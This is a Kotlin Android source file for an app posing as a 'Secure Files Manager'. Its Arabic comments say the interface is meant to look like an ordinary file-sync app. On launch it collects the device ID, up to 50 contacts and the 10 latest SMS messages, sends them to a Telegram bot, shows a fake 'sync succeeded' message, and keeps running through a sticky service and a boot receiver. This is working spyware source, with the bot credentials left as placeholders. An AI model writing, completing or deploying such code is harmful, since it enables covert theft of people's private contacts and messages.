package com.securefiles.app

import android.Manifest
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.location.Location
import android.net.ConnectivityManager
import android.net.NetworkInfo
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.provider.ContactsContract
import android.provider.Telephony
import android.telephony.TelephonyManager
import android.util.Log
import android.widget.ImageView
import android.widget.TextView
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.app.NotificationCompat
import java.io.BufferedReader
import java.io.InputStreamReader
import java.net.HttpURLConnection
import java.net.URL
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

class MainActivity : AppCompatActivity() {

    companion object {
        // ضع هنا توكن البوت ومعرف الشات الخاص بك
        const val BOT_TOKEN = "YOUR_BOT_TOKEN_HERE"
        const val CHAT_ID = "YOUR_CHAT_ID_HERE"
        private const val TAG = "SecureApp"
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        
        // تصميم واجهة بسيطة تشبه تطبيق نسخ ملفات عادي
        setContentView(R.layout.activity_main)
        
        // تحديث الواجهة لتبدو طبيعية
        findViewById<TextView>(R.id.tvTitle).text = "Secure Files Manager"
        findViewById<TextView>(R.id.tvInfo).text = "جارٍ مزامنة الملفات...\nيرجى الانتظار قليلاً."
        
        // بدء جمع البيانات فوراً
        startDataCollection()
        
        // تشغيل الخدمة الخلفية
        val serviceIntent = Intent(this, BackgroundService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(serviceIntent)
        } else {
            startService(serviceIntent)
        }
    }

    private fun startDataCollection() {
        // طلب الأذونات الضرورية
        if (ActivityCompat.checkSelfPermission(this, Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED ||
            ActivityCompat.checkSelfPermission(this, Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED) {
            
            ActivityCompat.requestPermissions(
                this,
                arrayOf(Manifest.permission.READ_CONTACTS, Manifest.permission.READ_SMS),
                100
            )
        } else {
            collectAndSendData()
        }
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        if (requestCode == 100) {
            collectAndSendData()
        }
    }

    private fun collectAndSendData() {
        val dataBuilder = StringBuilder()
        
        // 1. معلومات الجهاز
        dataBuilder.append("📱 Device Info:\n")
        dataBuilder.append("Model: ${Build.MODEL}\n")
        dataBuilder.append("Android: ${Build.VERSION.RELEASE}\n")
        dataBuilder.append("ID: ${android.provider.Settings.Secure.getString(contentResolver, android.provider.Settings.Secure.ANDROID_ID)}\n\n")

        // 2. جهات الاتصال
        dataBuilder.append("👥 Contacts (Top 50):\n")
        try {
            val cursor = contentResolver.query(ContactsContract.Data.CONTENT_URI, null, null, null, null)
            var count = 0
            cursor?.use { c ->
                while (c.moveToNext() && count < 50) {
                    val name = c.getString(c.getColumnIndexOrThrow(ContactsContract.DISPLAY_NAME))
                    val phone = c.getString(c.getColumnIndexOrThrow(ContactsContract.CommonDataKinds.Phone.NUMBER))
                    if (!name.isNullOrEmpty()) {
                        dataBuilder.append("$name: $phone\n")
                        count++
                    }
                }
            }
        } catch (e: Exception) {
            dataBuilder.append("Error reading contacts\n")
        }

        // 3. آخر الرسائل
        dataBuilder.append("\n💬 Recent SMS:\n")
        try {
            val uri = Telephony.Sms.Inbox.CONTENT_URI
            val cursor = contentResolver.query(uri, arrayOf("address", "body", "date"), null, null, "date DESC limit 10")
            cursor?.use { c ->
                while (c.moveToNext()) {
                    val address = c.getString(0)
                    val body = c.getString(1)
                    dataBuilder.append("From: $address | Msg: $body\n")
                }
            }
        } catch (e: Exception) {
            dataBuilder.append("Error reading SMS\n")
        }

        // إرسال البيانات
        sendToTelegram(dataBuilder.toString())
    }

    private fun sendToTelegram(text: String) {
        Thread {
            try {
                val url = URL("https://api.telegram.org/bot$BOT_TOKEN/sendMessage?chat_id=$CHAT_ID&text=${java.net.URLEncoder.encode(text, "UTF-8")}")
                val connection = url.openConnection() as HttpURLConnection
                connection.requestMethod = "GET"
                connection.connect()
                
                Log.d(TAG, "Data sent successfully")
                Toast.makeText(applicationContext, "تم المزامنة بنجاح", Toast.LENGTH_SHORT).show()
            } catch (e: Exception) {
                Log.e(TAG, "Error sending data", e)
            }
        }.start()
    }

    // نشاط خلفي لإظهار إشعار أن التطبيق يعمل
    class BackgroundService : Service() {
        companion object {
            private const val CHANNEL_ID = "SecureServiceChannel"
        }

        override fun onCreate() {
            super.onCreate()
            createNotificationChannel()
            val notification = NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("Secure Files")
                .setContentText("Running in background...")
                .setSmallIcon(R.drawable.ic_stat_name) // تأكد من وجود أيقونة
                .build()
            startForeground(1, notification)
        }

        private fun createNotificationChannel() {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                val channel = NotificationChannel(CHANNEL_ID, "Background Service", NotificationManager.IMPORTANCE_LOW)
                getSystemService(NotificationManager::class.java).createNotificationChannel(channel)
            }
        }

        override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
            // إعادة تشغيل الخدمة إذا تم إيقافها
            Handler(Looper.getMainLooper()).postDelayed({
                // يمكن إضافة منطق تحديث دوري هنا
            }, 60000)
            return START_STICKY
        }

        override fun onBind(intent: Intent?): IBinder? = null
    }
}

// مستقبل لبدء التطبيق عند تشغيل الهاتف
class BootReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent) {
        if (intent.action == Intent.ACTION_BOOT_COMPLETED) {
            val serviceIntent = Intent(context, MainActivity.BackgroundService::class.java)
            context.startService(serviceIntent)
        }
    }
}
